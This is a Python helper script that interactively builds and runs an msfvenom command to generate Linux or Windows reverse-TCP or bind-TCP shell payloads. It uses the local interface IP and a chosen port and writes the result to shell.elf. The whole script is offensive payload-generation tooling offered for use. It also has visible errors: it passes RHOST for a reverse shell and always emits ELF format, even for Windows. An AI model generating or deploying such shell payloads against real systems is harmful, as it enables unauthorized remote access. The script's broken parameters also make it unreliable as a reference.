#!/bin/python3

import os
import socket
import fcntl
import struct
import platform
import sys

if not platform.system() == "Linux":
    print(f"{platform.system()} detected, this script only runs on linux, exiting...")
    sys.exit(1)

command = "msfvenom -p"

def user_choice(options):
    while True:
        index = 0
        for item in options:
            index += 1
            print(f"{index}: {item}")
        try:
            user_input = int(input("Enter your choice: "))
            if command == "msfvenom -p":
                return f"{command} {options[user_input-1]}"

            return f"{command}/{options[user_input-1]}"
        except:
            print(f"Input not ok! Try entering a number from 1-{len(options)}")

def select_port():
    while True:
        try:
            user_input = int(input("Enter your desired port: "))
            if user_input > 0 and user_input < 65536:
                return user_input
            else:
                raise
        except:
            print(f"Input not ok! Please enter a valid port number")

def get_ip(interface):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    iface = struct.pack("256s", interface.encode()[:15])
    result = fcntl.ioctl(s.fileno(), 0x8915, iface)
    return socket.inet_ntoa(result[20:24])

options = ["linux", "windows"]
command = user_choice(options)

options = ["x64", "x86"]
command = user_choice(options)

options = ["shell_reverse_tcp", "shell_bind_tcp"]
command = user_choice(options)

port = select_port()

interfaces = os.listdir('/sys/class/net/')
index = 0
for item in interfaces:
    index += 1
    print(f"{index}: {item}")
user_input = int(input("Enter your choice: "))
ip = get_ip(interfaces[user_input-1])

command = f"{command} RHOST={ip} LPORT={port} -f elf > shell.elf"

print("Generating shell...")

os.system(command)

print(command)
